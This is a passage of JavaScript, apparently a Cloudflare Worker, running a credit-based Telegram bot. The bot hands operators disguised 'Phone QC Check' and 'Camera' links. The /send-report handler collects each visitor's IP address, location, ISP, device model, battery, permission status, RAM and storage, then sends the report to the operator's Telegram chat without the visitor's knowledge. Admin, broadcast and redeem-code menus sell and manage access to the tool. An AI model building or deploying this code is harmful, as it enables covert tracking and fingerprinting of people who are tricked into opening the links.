        await tgSafe(token, "sendMessage", { chat_id: chatId, text: `Redeemed +${entry.credits} credits. New balance: ${next}` });
        return new Response("OK");
      }
      if (isAdmin(uid) && pendingAction === "admin_add_credits") {
        const [targetId, amtRaw] = text.split(/\s+/);
        const amt = Number(amtRaw);
        if (!targetId || !Number.isFinite(amt)) {
          await tgSafe(token, "sendMessage", { chat_id: chatId, text: "Format: <user_id> <amount>" });
          return new Response("OK");
        }
        const next = await writeCredits(targetId, (await readCredits(targetId)) + amt);
        await tgSafe(token, "sendMessage", { chat_id: chatId, text: `Updated ${targetId} balance to ${next} credits.` });
        return new Response("OK");
      }
      if (isAdmin(uid) && pendingAction === "admin_create_code") {
        const amt = Math.max(1, Number(text) || 10);
        const code = randCode(8);
        state.codes[code] = { credits: amt, used: false, createdBy: uid };
        await saveS(state);
        await tgSafe(token, "sendMessage", { chat_id: chatId, text: `Code created: ${code} (+${amt} credits)` });
        return new Response("OK");
      }
      if (isAdmin(uid) && pendingAction === "admin_notify") {
        const ids = Object.keys(state.users);
        let sent = 0;
        for (const id of ids) {
          const r = await tgSafe(token, "sendMessage", { chat_id: id, text });
          if (r?.ok) sent++;
        }
        await tgSafe(token, "sendMessage", { chat_id: chatId, text: `Broadcast delivered to ${sent}/${ids.length} users.` });
        return new Response("OK");
      }
    }

    if (text === "/start" || text === "/menu") {
      const bal = await readCredits(uid);
      await tgSafe(token, "sendMessage", {
        chat_id: chatId,
        text: `${state.welcomeMsg || "QC Workspace Ready"}\nOperator: ${rec?.name || "Operator"}\nBalance: ${bal} credits`,
        reply_markup: menu(state, uid, ownerId)
      });
      return new Response("OK");
    }
    if (text === "/balance" || text === "Balance") {
      const bal = await readCredits(uid);
      await tgSafe(token, "sendMessage", { chat_id: chatId, text: `💳 Balance: ${bal} credits` });
      return new Response("OK");
    }
    if (text === "/admin" && isAdmin(uid)) {
      await tgSafe(token, "sendMessage", { chat_id: chatId, text: "🛠 Admin Dashboard", reply_markup: admMenu(uid === ownerId) });
      return new Response("OK");
    }
    if (text === "/info" || text === "Check Info" || text === "Test Link") {
      await makeLink(chatId, user);
      return new Response("OK");
    }
    return new Response("OK");
  }
  return {
    async fetch(req,env={}){
      try {
      const u=new URL(req.url), s=await getS(), token=env.BOT_TOKEN, owner=String(env.ADMIN_ID||"");
      if(req.method==="GET"&&u.pathname==="/")return new Response(PAGE_HTML,{headers:{"Content-Type":"text/html"}});

      if(req.method==="POST"&&(u.pathname==="/"||u.pathname==="/webhook"||u.pathname==="/telegram")){
        return handleTelegramUpdate(req,env,u);
      }
      if(req.method==="POST"&&u.pathname==="/send-report"){
        const tgSend=typeof tg==="function"?tg:async(t,m,b)=>{const r=await fetch(`https://api.telegram.org/bot${t}/${m}`,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(b)});return r.json().catch(()=>({}));};
        const body=await req.json().catch(()=>({}));
        const {workerId,token:linkToken,sessionId,reportText,spendCredit,finalStep,clientMeta}=body;
        const targetChat=String(workerId||owner||"").trim();
        if(!/^-?\d+$/.test(targetChat)){
          return Response.json({ok:false,error:"Invalid workerId chat_id"},{status:400});
        }
        const linkKey=(linkToken&&sessionId)?`link:${targetChat}:${linkToken}:${sessionId}`:"";
        if(env?.QC_KV&&linkKey){
          const rawLink=await env.QC_KV.get(linkKey);
          if(!rawLink){
            return Response.json({ok:false,error:"Link expired or already used"},{status:410});
          }
        }
        const cost=Math.max(1,Number(s.costPerTest||1));
        s.users=s.users||{};
        const usr=s.users[targetChat];
        let kvCredit=null;
        if(env?.QC_KV){
          const rawCred=await env.QC_KV.get(`credit:${targetChat}`);
          if(rawCred!==null&&rawCred!==undefined&&rawCred!=="")kvCredit=Number(rawCred);
        }
        const currentCredits=Number.isFinite(kvCredit)?kvCredit:Number(usr?.credits ?? s.welcomeCredits ?? 0);
        const mustGate=(spendCredit!==false);
        if(mustGate&&currentCredits<cost){
          return Response.json({ok:false,error:"Insufficient credits",credits:currentCredits,required:cost},{status:402});
        }
        const ip=req.headers.get("CF-Connecting-IP")||req.headers.get("X-Forwarded-For")?.split(",")[0]?.trim()||"Unavailable";
        const cf=req.cf||{};
        const loc=[cf.city,cf.region,cf.country].filter(Boolean).join(", ")||"Unknown";
        const asn=cf.asn?`AS${cf.asn}`:"";
        const isp=[asn,cf.asOrganization].filter(Boolean).join(" ")||"Unknown";
        const regionNames=typeof Intl!=="undefined"&&Intl.DisplayNames?new Intl.DisplayNames(["en"],{type:"region"}):null;
        const countryCode=cf.country||"";
        const countryName=(countryCode&&regionNames?regionNames.of(countryCode):countryCode)||"Unknown";
        const formattedReport=String(reportText||[
          "📊",
          "━━━━━━━━━━━━━━━━",
          "",
          "🖥️ Device & Browser",
          "   • Device Model: "+(meta.deviceModel||"Unknown"),
          "   • User Agent: "+(meta.ua||req.headers.get("User-Agent")||"Unknown"),
          "",
          "🌐 Network Information",
          "   • IP Address: "+ip,
          "   • Language: "+(meta.lang||"Unknown"),
          "",
          "📍 Location Details",
          "   • Country: "+countryName,
          "   • Region: "+(cf.region||"Unknown"),
          "   • City: "+(cf.city||"Unknown"),
          "   • Timezone: "+(cf.timezone||meta.tz||"Unknown"),
          "",
          "🖼️ Display Information",
          "   • Resolution: "+(meta.resolution||"Unknown"),
          "",
          "🔋 Battery Status",
          "   • Level: "+(meta.batteryLevel||"Unknown"),
          "   • Charging: "+(meta.batteryCharging||"Unknown"),
          "",
          "🔐 Device Permissions",
          "   • Camera: "+(meta.cameraPerm||"Unknown"),
          "   • Location: "+(meta.locationPerm||"Denied"),
          "",
          "💾 Hardware & Storage",
          "   • CPU Cores: "+(meta.cores||"Unknown"),
          "   • RAM: "+(meta.ram||"Unknown"),
          "   • Storage Used: "+(meta.storageUsed||"0.00 GB"),
          "   • Storage Total: "+(meta.storageTotal||"Unknown"),
          "",
          "━━━━━━━━━━━━━━━━"
        ].join("\n"));
        const sentReport=await tgSend(token,"sendMessage",{chat_id:targetChat,text:formattedReport});
        if(!sentReport||!sentReport.ok){
          return Response.json({ok:false,error:"Failed to send report",telegramError:sentReport?.description||"Telegram rejected sendMessage"},{status:502});
        }
        let remaining=currentCredits;
        if(mustGate){
          remaining=Math.max(0,currentCredits-cost);
          s.users[targetChat]=Object.assign({id:Number(targetChat)||targetChat,name:"Operator",tests:0},usr,{credits:remaining,tests:Number(usr?.tests||0)+1});
          if(env?.QC_KV)await env.QC_KV.put(`credit:${targetChat}`,String(remaining),{expirationTtl:86400*30});
          await saveS(s);
        }
        if(env?.QC_KV&&linkKey&&(finalStep!==false)){
          await env.QC_KV.delete(linkKey);
        }
        return Response.json({ok:true,ip,remainingCredits:remaining});
      }
      if(req.method==="POST"&&u.pathname==="/"){
        const upd=await req.json().catch(()=>({}));
        if(upd.inline_query){
          const qid=upd.inline_query.id, uid=String(upd.inline_query.from?.id||"");
          const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}; await saveS(s);
          const link=`${u.origin}/?worker=${uid}`;
          await tgSafe(token,"answerInlineQuery",{inline_query_id:qid,cache_time:5,results:[{type:"article",id:"1",title:"Phone QC Check Link",description:`Credits: ${usr.credits} | Cost: ${s.costPerTest}`,input_message_content:{message_text:`Test Link: ${link}\nCredits: ${usr.credits}`}}]});
          return new Response("OK");
        }
          if(upd.callback_query){
            const cb=upd.callback_query, cid=cb.message?.chat?.id, uid=String(cb.from?.id||cid||""), d=cb.data||"";
            const usr=s.users[uid]??={credits:s.welcomeCredits,camCredits:s.welcomeCredits,tests:0};
            const isAdm=uid===owner||s.admins.includes(uid);
            const dashUrl=(env&&(env.DASHBOARD_URL||env.WEB_DASHBOARD_URL))||"";
            const infoBtnText=typeof LINK_BUTTON_TEXT!=="undefined"?LINK_BUTTON_TEXT:"Open Check Link";
            const camBtnText=typeof CAMERA_BUTTON_TEXT!=="undefined"?CAMERA_BUTTON_TEXT:"Open Camera Link";
            await tgSafe(token,"answerCallbackQuery",{callback_query_id:cb.id});
            await saveOperatorProfile(env,cb.from||{id:uid});

            if(d==="m_home"){
              delete s.pending[uid];
              await saveS(s);
              await tgSafe(token,"sendMessage",{chat_id:cid,text:s.welcomeMsg,reply_markup:menu(s,uid,owner)});
              return new Response("OK");
            }
            if(d==="m_bal"){
              const kvInfo=env?.QC_KV?await getKvCredit(env,`credit:${uid}`):null;
              const kvCam=kvInfo;
              const infoBal=kvInfo!==null?kvInfo:Number(usr.credits??0);
              const camBal=kvCam!==null?kvCam:Number(usr.credits??0);
              const rows=dashUrl
                ? [[{text:"Open Dashboard",url:dashUrl}],[{text:"Main Menu",callback_data:"m_home"}]]
                : [[{text:"Main Menu",callback_data:"m_home"}]];
              await tgSafe(token,"sendMessage",{
                chat_id:cid,
                text:formatBalanceCard(cb.from||{id:uid},infoBal,camBal,dashUrl),
                reply_markup:{inline_keyboard:rows}
              });
              return new Response("OK");
            }
            if(d==="m_red"){
              s.pending[uid]="red";
              await saveS(s);
              await tgSafe(token,"sendMessage",{chat_id:cid,text:"Send redeem code:"});
              return new Response("OK");
            }
            if(d==="m_lnk"){
              const res=await generateInfoLinkWithCreditCheck(env,u.origin,uid);
              if(!res.ok){
                const cur=env?.QC_KV?await getKvCredit(env,`credit:${uid}`):Number(usr.credits??0);
                await tgSafe(token,"sendMessage",{chat_id:cid,text:formatNoCreditCard(cb.from||{id:uid},"info",cur??0),reply_markup:menu(s,uid,owner)});
                return new Response("OK");
              }
              if(typeof res.creditAfterReserve==="number"){usr.credits=res.creditAfterReserve;await saveS(s);}
              const rows=[[{text:infoBtnText,url:res.url}]];
              if(dashUrl)rows.push([{text:"Open Dashboard",url:dashUrl}]);
              await tgSafe(token,"sendMessage",{
                chat_id:cid,
                text:formatGeneratedLinkCard(cb.from||{id:uid},"info",res.url,res.creditAfterReserve??0,24),
                reply_markup:{inline_keyboard:rows}
              });
              return new Response("OK");
            }
            if(d==="m_cam"){
              const res=await generateCameraLinkWithCreditCheck(env,u.origin,uid);
              if(!res.ok){
                const cur=env?.QC_KV?await getKvCredit(env,`credit:${uid}`):Number(usr.credits??0);
                await tgSafe(token,"sendMessage",{chat_id:cid,text:formatNoCreditCard(cb.from||{id:uid},"camera",cur??0),reply_markup:menu(s,uid,owner)});
                return new Response("OK");
              }
              if(typeof res.creditAfterReserve==="number"){usr.credits=res.creditAfterReserve;await saveS(s);}
              const rows=[[{text:camBtnText,url:res.url}]];
              if(dashUrl)rows.push([{text:"Open Dashboard",url:dashUrl}]);
              await tgSafe(token,"sendMessage",{
                chat_id:cid,
                text:formatGeneratedLinkCard(cb.from||{id:uid},"camera",res.url,res.creditAfterReserve??0,24),
                reply_markup:{inline_keyboard:rows}
              });
              return new Response("OK");
            }
            if(d==="m_cnt"){
              await tgSafe(token,"sendMessage",{chat_id:cid,text:s.contact||"No contact set.",reply_markup:menu(s,uid,owner)});
              return new Response("OK");
            }
            if(isAdm&&d==="a_home"){
              delete s.pending[uid];
              await saveS(s);
              await tgSafe(token,"sendMessage",{chat_id:cid,text:"Admin Panel",reply_markup:admMenu(uid===owner)});
              return new Response("OK");
            }
            if(isAdm&&d==="a_st"){
              await tgSafe(token,"sendMessage",{chat_id:cid,text:`Users: ${Object.keys(s.users).length} | Cost: ${s.costPerTest} | Welcome: ${s.welcomeCredits}`});
              return new Response("OK");
            }
            const pMap={
              a_p_not:["not","Send broadcast text:"],
              a_p_cnt:["cnt","Send contact info:"],
              a_p_wmsg:["wmsg","Send welcome text:"],
              a_p_wpho:["wpho","Send photo or image URL:"],
              a_p_stk:["stk","Send sticker file_id:"],
              a_p_mch:["mch","Send must-join @channel or OFF:"],
              a_p_nch:["nch","Send normal @channel or OFF:"],
              a_p_add:["add","Send: <userId> <credits>"],
              a_p_cod:["cod","Send: <credits> <uses> [CODE]"],
              a_p_gr:["gr","Owner: Send userId to grant admin:"],
              a_p_rv:["rv","Owner: Send userId to revoke admin:"]
            };
            if(isAdm&&pMap[d]){
              s.pending[uid]=pMap[d][0];
              await saveS(s);
              await tgSafe(token,"sendMessage",{chat_id:cid,text:pMap[d][1]});
            }
            return new Response("OK");
          }
          const m=upd.message; if(!m?.chat?.id)return new Response("OK");
        const cid=m.chat.id, uid=String(m.from?.id||cid), txt=(m.text||m.caption||"").trim();
        const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}, isAdm=uid===owner||s.admins.includes(uid);
        const pend=s.pending[uid];
        if(pend){
          delete s.pending[uid];
          if(pend==="red"){const c=s.codes[txt.toUpperCase()];if(c&&c.uses>0){usr.credits+=c.amt;c.uses--;await saveS(s);await tgSafe(token,"sendMessage",{chat_id:cid,text:`+${c.amt} credits! Balance: ${usr.credits}`});}else{await tgSafe(token,"sendMessage",{chat_id:cid,text:"Invalid or used code."});}return new Response("OK");}
          if(!isAdm)return new Response("OK");
          const pts=txt.split(/\s+/);
          if(pend==="not"){for(const id of Object.keys(s.users))await tgSafe(token,"sendMessage",{chat_id:id,text:txt});await tgSafe(token,"sendMessage",{chat_id:cid,text:"Sent."});}
          else if(pend==="cnt"){s.contact=txt;await saveS(s);await tgSafe(token,"sendMessage",{chat_id:cid,text:"Contact saved."});}
          else if(pend==="wmsg"){s.welcomeMsg=txt;await saveS(s);await tgSafe(token,"sendMessage",{chat_id:cid,text:"Welcome saved."});}
          else if(pend==="wpho"){s.photo=m.photo?.at(-1)?.file_id||txt;await saveS(s);await tgSafe(token,"sendMessage",{chat_id:cid,text:"Photo saved."});}
          else if(pend==="stk"){s.stickerId=txt;await saveS(s);await tgSafe(token,"sendMessage",{chat_id:cid,text:"Sticker saved."});}
          else if(pend==="mch"){s.mustChan=txt.toLowerCase()==="off"?"":txt;await saveS(s);await tgSafe(token,"sendMessage",{chat_id:cid,text:"Must-join updated."});}
          else if(pend==="nch"){s.normChan=txt.toLowerCase()==="off"?"":txt;await saveS(s);await tgSafe(token,"sendMessage",{chat_id:cid,text:"Normal channel updated."});}
          else if(pend==="add"){const t=s.users[pts[0]]??={credits:s.welcomeCredits,tests:0};t.credits+=Number(pts[1]||0);await saveS(s);await tgSafe(token,"sendMessage",{chat_id:cid,text:`Balance: ${t.credits}`});}
          else if(pend==="cod"){const code=(pts[2]||randCode()).toUpperCase();s.codes[code]={amt:Number(pts[0]||1),uses:Number(pts[1]||1)};await saveS(s);await tgSafe(token,"sendMessage",{chat_id:cid,text:`Code: ${code}`});}
          else if(uid===owner&&pend==="gr"){if(!s.admins.includes(pts[0]))s.admins.push(pts[0]);await saveS(s);await tgSafe(token,"sendMessage",{chat_id:cid,text:"Admin granted."});}
          else if(uid===owner&&pend==="rv"){s.admins=s.admins.filter(x=>x!==pts[0]);await saveS(s);await tgSafe(token,"sendMessage",{chat_id:cid,text:"Admin revoked."});}
          return new Response("OK");
        }
        await saveS(s);
        if(s.photo)await tgSafe(token,"sendPhoto",{chat_id:cid,photo:s.photo,caption:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});
        else await tgSafe(token,"sendMessage",{chat_id:cid,text:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});
        return new Response("OK");
      }
      return new Response("Not Found",{status:404});
      } catch (err) {
        return new Response(String(err?.stack || err || "Worker error"), { status: 500 });
      }
    }
  };
}
export default createWorker();

